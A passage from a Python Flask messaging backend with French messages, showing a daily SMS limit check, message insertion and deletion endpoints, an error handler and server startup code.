            WHERE channel = 'sms' AND LOWER(sender) = LOWER(?) AND created_at LIKE ?
            """,
            (sender, f"{today_prefix}%"),
        ).fetchone()["cnt"]
        if used_today >= 10:
            conn.close()
            return jsonify({
                "status": "locked",
                "message": "Limite de 10 SMS/jour atteinte.",
                "smsUsedToday": used_today,
                "smsLimit": 10,
                "smsLocked": True,
            }), 429

    cur.execute(
        """
        INSERT INTO messages (sender, recipient, channel, msg_type, content, media_data, created_at, created_ts)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        """,
        (sender, recipient, channel, msg_type, content, media_data, time_str, now_ms),
    )
    if channel == "sms":
        used_today += 1
    conn.commit()
    conn.close()

    return jsonify({
        "status": "success",
        "smsUsedToday": used_today,
        "smsLimit": 10,
        "smsLocked": used_today >= 10,
    })


@app.route("/api/messages/<int:msg_id>", methods=["DELETE"])
def api_delete_message(msg_id):
    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute("DELETE FROM messages WHERE id = ?", (msg_id,))
    conn.commit()
    conn.close()
    return jsonify({"status": "success"})


@app.errorhandler(Exception)
def handle_unexpected_exception(exc):
    print("Erreur non gérée:", exc)
    return jsonify({"status": "error", "message": "Erreur interne du serveur"}), 500


try:
    init_db()
except Exception as exc:
    print("Erreur initialisation DB:", exc)

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    is_render = bool(os.environ.get("RENDER") or os.environ.get("PORT"))
    app.run(host="0.0.0.0", port=port, debug=not is_render)
